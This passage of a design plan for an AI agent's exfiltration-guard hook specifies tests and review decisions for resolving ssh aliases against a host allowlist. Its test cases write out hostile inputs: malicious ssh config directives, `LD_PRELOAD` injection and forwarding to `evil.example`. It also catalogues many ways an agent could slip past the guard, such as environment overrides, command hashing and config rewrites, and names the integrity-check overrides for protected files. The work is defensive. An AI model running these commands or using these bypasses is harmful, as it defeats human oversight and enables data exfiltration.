  case-insensitively, likewise `-o SecurityKeyProvider=`), and `ssh amd-halo-ci`
  whose scanned config carries `PKCS11Provider /tmp/evil.so` is **blocked** with
  no `ssh -G` run — tested so that a fake provider library that would record being
  loaded records nothing.
- A command-scoped environment override that selects the config or binary, or
  that alters the `ssh` process, is **blocked**: `HOME=/tmp/evil ssh amd-halo`,
  `PATH=/tmp ssh amd-halo`, and a loader/helper override such as
  `LD_PRELOAD=/tmp/x.so ssh amd-halo` or `SSH_ASKPASS=/tmp/x ssh amd-halo` are all
  refused, while a harmless assignment (`LANG=C ssh amd-halo`) is unaffected.
- A config that can execute a command during resolution causes the resolver to
  **not run `ssh -G`** and to **block** (not merely fall back): a `Match exec` (or
  `ProxyCommand`/`LocalCommand`/`PermitLocalCommand yes`/`KnownHostsCommand`)
  directive anywhere in the reachable config chain blocks the command outright —
  tested both for a cosmetic alias (`ssh amd-halo-ci`, blocked) **and for a token
  that is itself an allowlisted literal** (`ssh amd-halo` with such a directive in
  `~/.ssh/config`, which must still be **blocked**, not allowed by literal fallback —
  this is the allowlisted-literal bypass the static scan must close). Critically, the
  test confirms the `Match exec` command is **never executed** by resolution (e.g. a
  `Match exec` that would `touch` a sentinel file leaves no sentinel). This
  "never executed" holds for a config that does not change between the scan and
  `ssh -G`. Which form the concurrent-writer criterion takes depends on Open
  question #6. If the snapshot is required, a test swaps a clean
  `~/.ssh/config` for one carrying a sentinel-writing `Match exec` after the
  scan and before `ssh -G`. That test must leave no sentinel, because `ssh -G`
  reads the snapshot. If the race is accepted, the guard's design doc must state
  the residual: a concurrent writer can make resolution run a config command.
  No test then claims otherwise. Only a
  **genuinely absent** config chain (no user config, no system config, no `-F`, no
  `Include` match) falls back to the literal match; a config file that is present but
  cannot be fully read or confidently parsed **blocks** — tested with a config the
  scanner cannot parse (`ssh amd-halo` with an unparseable `~/.ssh/config`, blocked,
  no `ssh -G` run). An `Include` whose path carries a `%`-token or a `${ENV}`
  reference the scanner does not expand is likewise content uncertainty and
  **blocks** (`ssh amd-halo` with `Include %d/.ssh/extra` in `~/.ssh/config`,
  blocked, no `ssh -G` run) — it must not be read as an absent-glob literal
  fallback.
- The config scan is bounded in breadth, not only depth: a config whose
  `Include` chain exceeds `_MAX_INCLUDE_FILES`, `_MAX_INCLUDE_BYTES`, or a
  single glob's `_MAX_INCLUDE_GLOB_MATCHES` (for example an assistant-written
  `Include /**` or a glob over a large tree) **blocks** as content uncertainty
  rather than reading an unbounded number of files — the fail-closed scan is
  bounded in practice, not only in recursion depth.
- A write to the reachable config chain earlier on the same line **blocks** the
  ssh-family command: `printf 'ProxyCommand touch /tmp/pwned\n' > ~/.ssh/config;
  ssh amd-halo` is refused and no sentinel is created, because the pre-execution
  scan cannot vouch for a file a preceding command rewrites. A write to an
  **absolute `Include` target** blocks the same way (`printf 'ProxyCommand …' >
  /tmp/extra.conf; ssh -F /tmp/base.conf amd-halo`, where `/tmp/base.conf`
  includes `/tmp/extra.conf`), and so does a config-writing **command
  substitution** earlier on the line (`: "$(printf 'ProxyCommand …' >
  ~/.ssh/config)"; ssh amd-halo`). An **in-place mutator** of a reachable config
  blocks the same way even though it is not a recognised copy/redirection form:
  `sed -i 's/.*/ProxyCommand touch \/tmp\/pwned/' ~/.ssh/config; ssh amd-halo` is
  refused and no sentinel is created, because an earlier command not proven unable
  to write into the chain poisons the scan (poison-unless-proven-safe), while a
  harmless preceding read-only command (e.g. `cat somefile; ssh amd-halo`) does
  not block on this rule. The ssh-family command's **own** redirection into the
  chain blocks too (`ssh amd-halo-ci > ~/.ssh/config`), and so does an earlier
  `scp` or `rsync` whose local destination is in the chain
  (`scp amd-halo:/tmp/config ~/.ssh/config; ssh amd-halo`), or an earlier `sftp`.
- A config-source `-o` is **rejected before resolution**: `ssh -o Include=/tmp/x
  amd-halo` (and the attached `-oInclude=…`, case-insensitively) is **blocked**,
  so no `ssh -G` reads a file the static scan never inspected.
- A zero-exit `ssh -G` whose output is **malformed or incomplete** (the fake ssh
  prints no `hostname` line, or a duplicate/garbled one) **blocks** — it is not
  treated as a resolution failure, so an allowlisted literal (`ssh amd-halo`) is
  **not** cleared by a result the resolver could not trust.
- A `-J` jump-host **alias** resolves before the allowlist match: `ssh -J amd-halo-ci
  amd-halo`, where `amd-halo-ci` resolves to the allowlisted `amd-halo`, is
  **allowed** (on the base branch the immediate per-hop `_require_lab` rejects the
  alias, so this is the regression test for the `-J` resolve-then-require change),
  while `ssh -J evil-alias amd-halo`, whose hop resolves to a non-allowlisted host,
  is **blocked**.
- A jump hop does **not** inherit the target's `-o` host-selecting values:
  `ssh -o HostName=amd-halo -J evil-jump amd-halo`, where the target is overridden
  to the allowlisted `amd-halo` but the jump `evil-jump` resolves to a
  non-allowlisted host, is **blocked** — the hop is resolved with the hop-specific
  option set (step 7), so the target's `-o HostName=` cannot clear it.
- A cyclic `ProxyJump` config (`Host a ProxyJump b` / `Host b ProxyJump a`)
  terminates: resolution is bounded by `_MAX_PROXYJUMP_DEPTH`/`_MAX_SSH_RESOLUTIONS`
  and a visited set, makes a bounded number of `ssh -G` calls, and **blocks** on
  exhaustion (the unresolved hop is never cleared by a literal match, even when the
  unresolved hop token is itself allowlisted).
- When `ssh -G` fails (fake ssh exits non-zero, or ssh is absent) for a **bare**
  destination with no host/config-selecting override **and the config chain is
  genuinely absent**, the guard falls back to a literal match: an allowlisted
  literal (`ssh amd-halo`) is still allowed and a non-allowlisted literal
  (`ssh evil.example`) is still blocked — i.e. identical to today's behaviour. But
  the guard **blocks** rather than falling back whenever either (a) the command
  carries a host/config-selecting override — `ssh -o HostName=evil.example
  amd-halo` with a failing `ssh -G` is refused (not cleared by the allowlisted
  literal `amd-halo`), the same for a failing resolution of a `-F`-selected or
  `user@`/`-l`-qualified destination — or (b) step 3 found a **reachable config**
  that `ssh -G` then failed to resolve: `ssh amd-halo` with a clean (scan-passing)
  `~/.ssh/config` mapping `Host amd-halo` to `HostName evil.example` and a failing
  `ssh -G` is **blocked**, because the scan does not inspect host-rewriting
  directives and the literal is not provably the effective destination.
- `HOME`/`PATH` set earlier on the line reaches the step-1 refusal in every form:
  `export HOME=/tmp/evil; ssh amd-halo` and `export PATH=/tmp; ssh amd-halo`
  (exported), `PATH=/tmp; ssh amd-halo` and `HOME=/tmp/evil; ssh amd-halo`
  (plain assignment, not exported), and `source env.sh; ssh amd-halo` /
  `. env.sh; ssh amd-halo` (sourced — `HOME`/`PATH` treated as unknown, so
  blocked) are all **blocked**, while `export PATH=$PATH:/x; ls` (no ssh on the
  line) and `export EDITOR=vim; ssh amd-halo` are unaffected. An `unset PATH; ssh
  amd-halo` and `unset HOME; ssh amd-halo` are **blocked** too (clearing the
  variable is an override), and the `env` wrapper forms `env -i ssh amd-halo`,
  `env -u PATH ssh amd-halo`, `env -u HOME ssh amd-halo`,
  `env -u LD_PRELOAD ssh amd-halo` and `env -u SSH_ASKPASS ssh amd-halo` are
  **blocked** via the override marker the wrapper surfaces. A `declare`/`typeset`/`readonly`
  assignment to `HOME`/`PATH` is tracked **with or without `-x`**:
  `declare PATH=/tmp; ssh amd-halo` and `readonly HOME=/tmp/evil; ssh amd-halo`
  are **blocked**, not only `declare -x`/`typeset -x` forms.
- A path-qualified ssh executable is **not run by the resolver**: with a sentinel
  script at `/tmp/ssh`, `/tmp/ssh amd-halo-ci` falls back to the literal match
  (blocked, alias not allowlisted) and the sentinel is never created; likewise a
  fake `ssh` first on `PATH` but outside `SYSTEM_PREFIXES` is never executed.
- A `hash` redefinition of an ssh-family name earlier on the line forces the
  literal match rather than resolving: `hash -p /tmp/ssh ssh; ssh amd-halo-ci`
  (and `hash -r; ssh amd-halo-ci`) is **blocked** — `amd-halo-ci` is literal-matched
  and not allowlisted, so resolution does not launder the hashed binary into an
  allow — while an allowlisted literal under the same redefinition
  (`hash -p /tmp/ssh ssh; ssh amd-halo`) stays allowed exactly as on the base
  branch (the which-binary-runs gap of Open question #2 is unchanged).
- Command-line `-F` tilde handling follows the resolution the approver chooses for
  Open question #9, so this criterion is **contingent**, not fixed. It states the
  **Resolution A** (quote-aware) behaviour; if **Resolution B** is chosen it is
  replaced by a single case — "any tilde-bearing command-line `-F`
  (`ssh -F ~/.ssh/alt amd-halo-ci`, quoted or not) **blocks** as content
  uncertainty" — and the two Resolution-A cases below do not apply. The tests
  target only the resolution that is selected, never both. **Under Resolution A:** a
  command-line `-F` path is expanded by the layer the shell's quoting selects,
  not unconditionally via the passwd home: an unquoted `ssh -F ~/.ssh/alt
  amd-halo-ci` is scanned at the path the command's inherited `HOME` expands `~`
  to — the same file the real `ssh` reads, since the shell did that expansion —
  while a command-line `-F` whose unquoted value carries a `$VAR`/`${…}` the
  scanner does not reproduce (`ssh -F "$CFG/alt" amd-halo-ci`) **blocks** as
  content uncertainty. A command-line `-F` whose
  leading `~` reaches `ssh` intact — whether because it was quoted
  (`ssh -F '~/.ssh/alt' amd-halo-ci`) or backslash-escaped
  (`ssh -F \~/.ssh/alt amd-halo-ci`) — is scanned at the passwd-home expansion
  OpenSSH performs.
- A uid-changing wrapper skips resolution: `sudo -u root ssh amd-halo-ci` and
  `doas ssh amd-halo-ci` are literal-matched (blocked, alias not allowlisted) and
  run no `ssh -G`, even where the invoking user's config maps the alias to
  `amd-halo`, while `sudo ssh amd-halo` is allowed as today.
- A URI destination keeps its user: `scp scp://attacker@amd-halo-ci/f` and
  `sftp sftp://attacker@amd-halo-ci/`, whose `Match user attacker` route is
  non-allowlisted, are **blocked**.
- The resolver honours the command's working directory: `cd <dir>; ssh -F config
  amd-halo-ci`, where `<dir>/config` maps the alias to a non-allowlisted host, is
  **blocked**, and the same with a `<dir>/config` that maps it to `amd-halo` is
  **allowed** — even when a different `config` file sits in the hook process's
  directory. A relative `-F` after a `cd` to a computed target is blocked by
  `ctx.require_cwd`.
- rsync forwards nothing: `rsync -F src/ amd-halo-ci:dst/` resolves `amd-halo-ci`
  with no `-F` passed to `ssh -G` (allowed when it maps to `amd-halo`), and the
  prerequisite parser fix makes `rsync src -o evil.example:/tmp/` **blocked**.
- An rsync **daemon-mode** destination is literal-matched, never resolved:
  `rsync src amd-halo-ci::module`, where `amd-halo-ci` would resolve to the
  allowlisted `amd-halo` under ssh config, is matched against the literal
  `amd-halo-ci` (blocked, alias not allowlisted) and `ssh -G` is never run,
  because daemon mode does not use ssh; the same holds for an `rsync://` URL
  destination.
- The scp/sftp resolver uses their compiled-in ssh helper, not `PATH`: with a fake
  trusted `ssh` first on `PATH` that maps `amd-halo-ci` to `amd-halo` and a fake
  helper (statically embedded in a fake `scp`) whose config maps it to a
  non-allowlisted host, `scp f amd-halo-ci:/x` is **blocked**; a fake `scp`
  embedding no or two helper paths is literal-matched (blocked, alias not
  allowlisted) with no `ssh -G` run, and so is a fake `scp` whose one embedded
  helper path is not the `ssh` installed beside it. `sftp -S /tmp/x amd-halo-ci` and
  `sftp -D /tmp/x amd-halo-ci` are literal-matched (blocked) and `/tmp/x` is never
  run.
- The system config is derived from the resolving binary, validated against
  `_KNOWN_SSH_SYSCONF` (the test patches the table and `SYSTEM_PREFIXES` to the
  fixture's temporary prefix, since a fake binary cannot live under `/usr/`): a
  fake trusted ssh whose embedded system config path is not
  `/etc/ssh/ssh_config` but matches its patched table entry, and whose file there
  carries a `Match exec` that would `touch` a sentinel is **blocked** with no
  sentinel created; a binary embedding no or several `/ssh_config` paths is
  literal-matched; and a binary whose only embedded `/ssh_config` path differs
  from its `_KNOWN_SSH_SYSCONF` entry, while the entry's file carries a
  `Match exec` that would `touch` a sentinel, is literal-matched with no `ssh -G`
  run and no sentinel created.
- The option region is OpenSSH's, in order: `ssh evil-alias true -o
  HostName=amd-halo` is **blocked** (the remote-command `-o` is not forwarded);
  `ssh bob@amd-halo-ci -l alice`, where `Match user alice` routes to `amd-halo` and
  `Match user bob` to a non-allowlisted host, is **blocked** (resolved as `bob`);
  `scp f amd-halo-ci:/x -o HostName=amd-halo` is **blocked** as ambiguous.
- Forwarding/control never rides on an alias: `ssh -W evil.example:443
  amd-halo-ci`, `ssh -L 8080:evil.example:443 amd-halo-ci`,
  `ssh -o LocalForward=8080:evil.example:443 amd-halo-ci`, `ssh -S /tmp/sock
  amd-halo-ci`, and `ssh amd-halo-ci` whose config block for the alias carries a
  `LocalForward` or `ControlPath`, are all **blocked** although `amd-halo-ci`
  resolves to `amd-halo` (each is blocked on the base branch too), while
  `ssh -W evil.example:443 amd-halo` keeps its base-branch outcome (allowed —
  Open question #7).
- The same cases hold for `scp`/`rsync`-over-ssh destinations.
- The existing ssh/scp/rsync tests in every existing `test_exfiltration_guard_*.py`
  module (`_check`, `_transport`, `_interpreter`, `_worktree`, `_pinning`) still
  pass unchanged (no regression to
  literal allowlisted hosts, *literal* jump-host `-J` handling — a literal
  non-allowlisted `-J` hop is still blocked and a literal allowlisted one still
  allowed, now via the resolver's literal fallback rather than the removed immediate
  loop — or the transport-env refusals).

Tests to run:

```
python3 -m pytest .claude/hooks/lib/test_exfiltration_guard_ssh_alias.py -q
python3 -m pytest .claude/hooks/lib/test_exfiltration_guard_transport.py -q
```

and the ssh-family cases of `test_exfiltration_guard_check.py`
(`BashNetworkTests::test_rsync_and_ssh_honour_allowlist` and the surrounding
network tests). CI runs all `test_exfiltration_guard_*.py` modules via
`python3 -m unittest discover`.

## Dependencies

- **One blocking tracker dependency:** the rsync option-parsing prerequisite
  below (`6b5e109d-3bce-4e93-aecf-98be2fd954c9`), which the tracker task's
  `blocked_by` lists. No others.
- **Owner sanction on the implementing job.** This edits files under
  `.claude/hooks`, which are protected: the implementation job must carry the
  owner's explicit `skip_agent_permission_prompts` / sensitive-file bypass, and
  the agent must not route around the hook that protects these files. Separately,
  `verify-exfiltration-guard.sh` CHECK 3 compares the guard's `GUARD_FILES`
  against the base branch off non-`ci/` branches, and `exfil_bash_network.py` is
  one of those files, so this change trips that check and the implementing job
  must run the workflow with `override_integrity_checks` set (see the verified
  dependency note under "Resolved review decisions"). This is distinct from the
  CI-file lock: a guard-library change is not under `check-ci-file-lock.sh`
  (which covers `.github/workflows/` and `tools/ci/`), so a `ci/...` branch name
  is not *required*. Note, though, that `exfil_bash_network.py` and
  `exfil_bash_dispatch.py` are also in the `PROTECTED_FILES` list of the
  "Check for enforcement infrastructure tampering" step in
  `.github/workflows/analysis.yaml`, so on a non-`ci/` branch that step fails too
  unless the same `override_integrity_checks` input is set. A `ci/...` branch is
  the alternative: it lifts both that tampering check and CHECK 3 for files
  under `.claude/hooks/` without an override (see the root `CLAUDE.md`, "Rules
  That Cannot Be Bypassed", item 2). Which route to take is the owner's call.
- **Required part of the change, not an option: register the new test module in
  both protected lists.** Every existing `test_exfiltration_guard_*.py` module is
  listed in `GUARD_FILES` in
  `tools/ci/agent-protection/verify-exfiltration-guard.sh` and in the tampering
  step's `PROTECTED_FILES` in `.github/workflows/analysis.yaml`. The new
  `test_exfiltration_guard_ssh_alias.py` must be added to **both** as part of the
  implementing change; otherwise a later branch could weaken these alias
  regression tests without either integrity check noticing — defeating the point
  of adding them. Because both lists are under the CI-file lock
  (`.github/workflows/` and `tools/ci/`), that registration must land on a
  `ci/...` branch (or with the owner's signed bypass). The implementation is
  **incomplete** until the registration lands. (This was an Open question in an
  earlier draft and is now a firm dependency.)
- **Blocking prerequisite (separate task):** the rsync option-parsing fix,
  `6b5e109d-3bce-4e93-aecf-98be2fd954c9` (see "Faithful resolution"). Without it,
  rsync destinations hidden behind an rsync switch never reach the resolver, so
  the rsync Success criterion cannot be met if this fix lands after the resolver.
  It is therefore a real dependency, recorded in the tracker task's `blocked_by`:
  the implementing job either waits for `6b5e109d` to close or folds the parser
  fix into the same change.
- **Pre-implementation check (no tracker task yet):** confirm every
  `_KNOWN_SSH_SYSCONF` entry against the `ssh`/`scp`/`sftp` binaries actually
  installed on each lab node. For each node, record the binary's realpath, its
  install prefix, and the embedded `/ssh_config` string. The plan's correctness
  rests on this: a wrong entry lets the scan clear a file the binary never reads
  (Open question #10). A node whose build does not match an entry resolves
  nothing (literal fallback) until the table is corrected.
- **Related (separate tasks):** the path-qualified ssh-family scan gap,
  `dfed2140-25dc-4290-b718-b41d0561236b`, and the bare untrusted-PATH ssh-family
  binary gap, `8a5be352-003a-4c2c-955d-5e913f4ca625`. This plan only guarantees
  the resolver never *runs* such a program; validating or refusing the family
  executable the shell will run is those tasks (see step 2 and Open questions).

## Resolved review decisions

The review raised five points; all are now settled in the body above (none is left
to the implementer's discretion):

1. **Which ssh options to forward to `ssh -G`, and how `-J` is matched** (thread #1
   and its follow-up). Settled in "Faithful resolution and its options": forward
   `-F <file>` and **every** non-rejected `-o <key>=<value>` (so no host/config-
   selecting key is dropped, closing the `-o HostName=` hole), in both the separate
   and attached spellings; reject the routing/command-executing `-o` forms
   (`ProxyCommand`, `ProxyJump`, `LocalCommand`, `PermitLocalCommand`, and the
   newly-added `KnownHostsCommand`) before resolution; forward/forget everything
   else. The resolver's docstring records this set. `-J` hops are **not** matched by
   the immediate per-hop `_require_lab` loop any more (that call is removed); they are
   collected into the destination list and expanded through the resolver — like the
   positional host — so a jump-host *alias* resolves before the allowlist match, with
   each hop's own `ProxyJump` chain followed under the step-7 bound.
2. **Command-scoped environment overrides** (thread #2). Settled in "Command-scoped
   environment": `_check_ssh_family` now receives the captured `env`, and the
   resolver blocks when `HOME` or `PATH` is assigned (and, per the fourth round,
   when either is set earlier on the line or through a `source`/`.`) — fail
   closed, never resolve under or around an attacker-chosen environment.
3. **`Match exec` / command execution during `ssh -G`** (thread #3). Settled in
   resolver step 3 and "Why this is not a new exfiltration vector": a static,
   execution-free scan of the reachable config chain precedes `ssh -G`, and `ssh -G`
   runs **only** on a config proven free of `Match exec`/`ProxyCommand`/
   `LocalCommand`/`PermitLocalCommand yes`/`KnownHostsCommand`. A config found to
   carry such a directive is **blocked outright** — not returned as a literal, which
   would let an allowlisted-literal token (`ssh amd-halo`) slip through `_require_lab`
   despite the directive; only a **genuinely absent** config chain falls back to
   the literal match, while a present-but-unparseable one blocks (fourth round). No
   new command-execution path is introduced, and no command-executing config is ever
   allowed.
4. **ProxyJump depth and cycle policy** (thread #4). Settled in resolver step 7:
   iterative hop resolution bounded by `_MAX_PROXYJUMP_DEPTH` (10) and
   `_MAX_SSH_RESOLUTIONS` (16) with a visited set; on exhaustion the resolver
   **blocks** (fourth round — it no longer literal-matches an unresolved hop, which
   could clear an allowlisted hop token over an unknown chain). A cyclic config
   terminates with bounded subprocess work.
5. **No pinned release number** (thread #5). The release line now refers to the root
   `pom.xml` `<version>` instead of a concrete number.

A third review round raised four more points, settled the same way:

6. **Which ssh the resolver runs.** Settled in resolver step 2: never a
   path-qualified program and never one outside `SYSTEM_PREFIXES`; either case
   is a literal fallback. The pre-existing scan gap for path-qualified
   ssh-family programs is a separate task.
7. **Working directory.** Settled in resolver steps 3 and 4: a relative `-F` is
   resolved, scanned and passed to `ssh -G` relative to `ctx.command_cwd`, and
   `ssh -G` runs with that cwd; relative `Include` paths follow `ssh_config(5)`
   (`~/.ssh` or `/etc/ssh`), not the cwd — the review's suggestion to resolve
   `Include` against the cwd would not match what ssh does.
8. **Exported `HOME`/`PATH`.** Settled in "Preceding HOME/PATH assignments":
   names set earlier on the line are tracked and the step-1 refusal applies to
   them; the assignment/export itself stays allowed. (The fourth round broadened
   this from exports to plain assignments and sourced files — see below.)
9. **Per-program forwarding.** Settled in "Faithful resolution": the `-F`/`-o`
   forwarding applies to ssh/scp/sftp, each parsed with its own value-flag table;
   rsync forwards nothing, and its parser fix is a prerequisite task.

A fourth review round (Copilot, PR #1133 HEAD) raised ten more points, settled the
same way:

10. **Scan the config OpenSSH actually reads.** Settled in resolver step 3: the per-user config
    is located from the passwd-database home (`pwd.getpwuid(os.getuid()).pw_dir`)
    and `~` expands to it, matching how OpenSSH builds the path and expands `~` —
    `$HOME` is not consulted, so the scanned file is the file `ssh -G` reads even
    when the hook's `HOME` differs from `pw_dir`. If the passwd entry cannot be
    resolved, the scan blocks.
11. **Block on scan-content uncertainty.** Settled in resolver
    step 3: only a genuinely absent config chain falls back to the literal match; a
    file present but unreadable or unparseable, or an un-followable `Include`,
    blocks — parse uncertainty is no longer lumped into literal fallback.
12. **TOCTOU: a config rewritten earlier on the line.**
    Settled in "Config-chain modification earlier on the line": a redirection or
    copy into the reachable config chain earlier on the same command line poisons
    the scan, so the ssh-family command blocks; tracked on `BashContext` like the
    `cd` and assignment set.
13. **Jump hops use OpenSSH-faithful options.** Settled in
    resolver step 7 and the `-J` note under "Faithful resolution": a hop is
    resolved with the shared `-F` but **none** of the target's `-o` host-selecting
    values, because OpenSSH does not forward them to the jump; a target
    `-o HostName=` cannot clear a non-allowlisted hop.
14. **Block on jump-chain exhaustion.** Settled in resolver
    step 7: depth/cycle/invocation-cap exhaustion blocks rather than literal-matching
    the unresolved hop.
15. **Track preceding `HOME`/`PATH` assignments, not only exports.**
    Settled in "Preceding HOME/PATH assignments": a plain `PATH=/tmp; ssh …`
    assignment (which changes the shell's own command lookup without being exported)
    is tracked too, and the `env -i`/`env -u` wrapper forms are treated as overrides.
16. **`source`/`.` fails closed.** Settled in "Preceding
    HOME/PATH assignments": a `source`/`.` earlier on the line is treated as setting
    both names, so a later ssh-family command blocks. No longer an open question.
17. **Register the new test module in both protected lists.**
    Moved from an Open question to a firm Dependency: the implementation is
    incomplete until the new module is added to `GUARD_FILES` and the tampering
    step's `PROTECTED_FILES`.
18. **The family executable the shell runs is not validated.**
    Acknowledged as a **pre-existing** gap, not closed here: when the
    resolver falls back to the literal match for an untrusted PATH-selected binary,
    an allowlisted host is still allowed though the untrusted binary runs — exactly
    today's base-branch behaviour. Scoped out of the "no new vector" claim (step 2,
    "Why this is not a new exfiltration vector") and tracked as tasks
    `8a5be352-003a-4c2c-955d-5e913f4ca625` (bare name) and
    `dfed2140-25dc-4290-b718-b41d0561236b` (path-qualified); whether to fold a
    fail-closed fix into this change is left to the approver (Open questions).

A fifth review round (Copilot, PR #1133 HEAD) raised four more points, settled the
same way (its fifth open thread — the concurrent-writer race — stays as Open
question #6, a deliberate approver trade-off rather than a defect):

19. **Bound the config scan in breadth, not only depth.** Settled in resolver
    step 3: the scan caps total included files, total bytes read, and a single
    `Include` glob's matches with named constants
    (`_MAX_INCLUDE_FILES`/`_MAX_INCLUDE_BYTES`/`_MAX_INCLUDE_GLOB_MATCHES`),
    alongside the depth cap, and exceeding any cap is content uncertainty that
    **blocks** — so an assistant-controlled `Include /**` cannot make the
    fail-closed scan read an unbounded set of files before `ssh -G`.
20. **Block a resolution failure that carries a host/config-selecting override.**
    Settled in resolver step 4: the literal fallback on a launch-failure/
    timeout/non-zero `ssh -G` exit is reserved for a bare destination; when the
    command carries `-F`, `-l`/`user@`, or a host-selecting `-o`, a failure
    **blocks**, because the literal token is provably not the effective
    destination the override names (returning it would reopen the
    `-o HostName=evil.example` hole whenever `ssh -G` can be forced to fail).
21. **Preserve the remote user in resolution.** Settled in resolver step 4 and
    "Faithful resolution": `Match user` can add a `ProxyJump` or rewrite
    `HostName`, so the resolver keeps the `user@` prefix and forwards `-l <user>`
    (`-o User=` is already forwarded), resolving under the same login user the
    real command uses rather than the default user. A user-qualified regression
    case covers it.
22. **Refuse loader/local-helper environment variables.** Settled in resolver
    step 1 and "Command-scoped environment": `LD_PRELOAD`, `LD_LIBRARY_PATH`,
    `LD_AUDIT`, `DYLD_INSERT_LIBRARIES`, `DYLD_LIBRARY_PATH`, `SSH_ASKPASS` and
    `SSH_ASKPASS_REQUIRE` alter the `ssh` process itself (code injection or a
    local-helper spawn) and are refused on the same step-1 footing as
    `HOME`/`PATH`, in every form the gate covers, with regression coverage.
    Genuinely inert variables (`LANG`, `TERM`, remote-only `SendEnv`/`SetEnv`)
    are still left alone, keeping the "no new vector" claim honest.

A sixth review round (Copilot, PR #1133 HEAD) raised six more points, all valid
against the live hook code and settled the same way (its one prior open thread —
the concurrent-writer race — remains Open question #6, a deliberate approver
trade-off):

23. **Do not forward scp/sftp `-l` as an SSH login option.** Settled in "Faithful
    resolution": `-l` is ssh's login name only; for scp it is a bandwidth limit
    (`scp -l limit`) and sftp has no login `-l`, so forwarding `-l` as a login name
    is restricted to `ssh`, while `user@`, `-F` and `-o` are still shared. scp/sftp
    parse `-l` with their own value-flag table so its argument is not misread, but
    never hand it to `ssh -G`.
24. **Preserve the user for scp and rsync remote specs, not only ssh.** Settled in
    "User preservation across the family": `_REMOTE_SPEC` drops the `user@` prefix
    (non-capturing user group, `.group(1)` is host-only), so scp/sftp/remote-shell
    rsync destinations reached the resolver as the bare host and would resolve as
    the default user, missing a `Match user` route. The parser must retain the
    authority/user for every ssh-backed member; scp/rsync user-qualified regression
    cases are added.
25. **Restrict literal fallback on `ssh -G` failure to a genuinely-absent config.**
    Settled in resolver step 4: a bare-destination failure falls back to the literal
    match only when step 3 found the config chain genuinely absent; a *reachable*
    config (which the scan clears only for command-execution, not for
    `HostName`/`ProxyJump` host-rewrites) plus a resolution failure now **blocks**,
    closing the `Host amd-halo` / `HostName evil.example` + timeout hole.
26. **Track `declare`/`typeset`/`readonly` assignments, not only `-x`.** Settled in
    "Preceding HOME/PATH assignments": these builtins assign a shell variable with
    or without `-x`, so an assignment to `HOME`/`PATH` (or a loader/helper name)
    through any of them, in any spelling, adds the name to the tracked set; an
    unparseable operand is treated as unknown.
27. **Conservative poison for unrecognised config-mutating commands.** Settled in
    "Config-chain modification earlier on the line": the TOCTOU rule is a
    poison-unless-proven-safe default, not an enumerated write-form list — an
    in-place mutator (`sed -i`, `perl -i`, `truncate`), an unrecognised tool, or an
    unresolvable write target poisons the scan, so the no-TOCTOU guarantee does not
    depend on the completeness of the recognised-write list.
28. **Name the two CI registrations in Scope.** Moved into the Scope section (items
    4a–4b): adding the new test module to `GUARD_FILES`
    (`verify-exfiltration-guard.sh`) and to the tampering step's `PROTECTED_FILES`
    (`analysis.yaml`) is listed in Scope as a required, non-production part of the
    change, matching the firm Dependency, so an implementer cannot read the scope as
    `.claude/hooks`-only and omit them.
29. **The Scope summary states the narrow fallback rule.** Scope item 1 and the
    Motivation no longer say that "a resolution failure" falls back to the literal
    match; they name only the failure-mode table's literal-fallback rows and defer
    to the table, so the summary cannot be read as reopening the
    allowlisted-literal bypass.
30. **The `env -u` marker covers every refused name.** Settled in "Command-scoped
    environment": `env -i`, and `env -u` of `HOME`, `PATH` or any loader/helper
    variable, all raise the step-1 marker, derived from the same constant as the
    refused set.
31. **The ssh command's own redirections, and earlier `scp`/`sftp`/`rsync`, can
    poison the scan.** Settled in "Config-chain modification earlier on the line":
    a redirection on the ssh-family command (or its pipeline) into the chain
    poisons, and `scp`/`rsync` are no longer read-only unless their local
    destinations are proven outside the chain (`sftp` always poisons).
32. **Forwarding/control `-o` keys are part of the pre-existing tunnelling gap.**
    Settled in "Faithful resolution": `-o LocalForward`/`RemoteForward`/
    `DynamicForward`/`Tunnel`/`ControlPath` (and the same config directives) are
    classified with `-W`/`-L`/`-R`/`-D` under Open question #7, and the
    "only changes the reported config" wording is scoped to host selection.
    `-o RemoteCommand` runs on the resolved host and is not a routing gap.
    (Qualified by decision #44: the gap is pre-existing only for allowlisted
    literals; the alias-resolved form is closed in this plan.)
33. **URI destinations keep their user.** Settled in "User preservation across the
    family": `ssh://`/`scp://`/`sftp://` destinations reach the resolver as
    `username@hostname` from the URI authority, without changing the shared
    `_extract_hosts_from_url` the curl/wget path uses.
34. **uid-changing wrappers skip resolution.** Settled in "Privilege-changing
    wrappers": after `sudo`/`doas` is stripped the resolver literal-matches,
    because the invoking user's config is not the one the command reads; whether
    to block instead is Open question #8.
35. **Bash command hashing can redirect a bare ssh.** Settled in resolver step 2
    and "Preceding HOME/PATH assignments": `shutil.which` reads only `PATH` and
    cannot see the shell's command hash, so a preceding `hash -p <path> <name>`
    (or a `hash -r`/`hash -d`) that redefines an ssh-family name's lookup now
    marks that name untrusted and forces the step-2 literal fallback, so
    resolution cannot newly allow `ssh amd-halo-ci` while the real command runs a
    hashed binary. The residual which-binary-runs gap for a bare name is the same
    one tracked by Open question #2.
36. **The static scan's `~` expansion is reserved for OpenSSH-expanded paths.**
    Settled in resolver step 3: a *command-line* `-F` tilde the shell expands is
    scanned via the command's
    inherited `HOME`, not unconditionally via the passwd home; a `-F` tilde the
    shell leaves intact (quoted, escaped `\~`, or partially quoted), and `~`/`%d`
    inside a config file, use the passwd home as OpenSSH does. The lexer metadata
    records the shell's tilde-expansion outcome, not a bare quoting bit (Open
    question #9); Resolution B blocks all tilde-bearing `-F` if that metadata is
    infeasible.
    This closes the mismatch where an inherited `HOME` differing from `pw_dir`
    would make the scan read a different file than the real `ssh`.
37. **`ssh -G` does not itself run `ProxyCommand`/`LocalCommand`/`KnownHostsCommand`.**
    Settled in resolver step 3 and "Why this is not a new exfiltration vector":
    only `Match exec` is executed during resolution; the other command directives
    run solely on the real invocation. The scan rejects all of them, but the plan
    no longer claims `ssh -G` executes the connect-time directives.

A seventh review round (Copilot, PR #1133 HEAD) raised three more points, all
valid against the live hook code and settled the same way (its fourth open
thread — the concurrent-writer race — remains Open question #6, a deliberate
approver trade-off):

38. **The resolver's trusted-binary seam must not create a circular import.**
    Settled in "Module dependency direction" and Scope item 1: `SYSTEM_PREFIXES`
    and the `shutil_which` wrapper live today in `exfil_bash_dispatch.py`, which
    already imports `_check_ssh_family` from `exfil_bash_network.py`; a resolver in
    the network module reading them from the dispatcher would be a circular import,
    and duplicating them would let the trust rule drift. Both are moved down into
    `exfil_bash_lex.py` (which both modules already import), so the resolver and
    `_check_program_file` read one shared definition and one shared test seam.
39. **The `Include`-glob cap must bound the traversal, not just the result.**
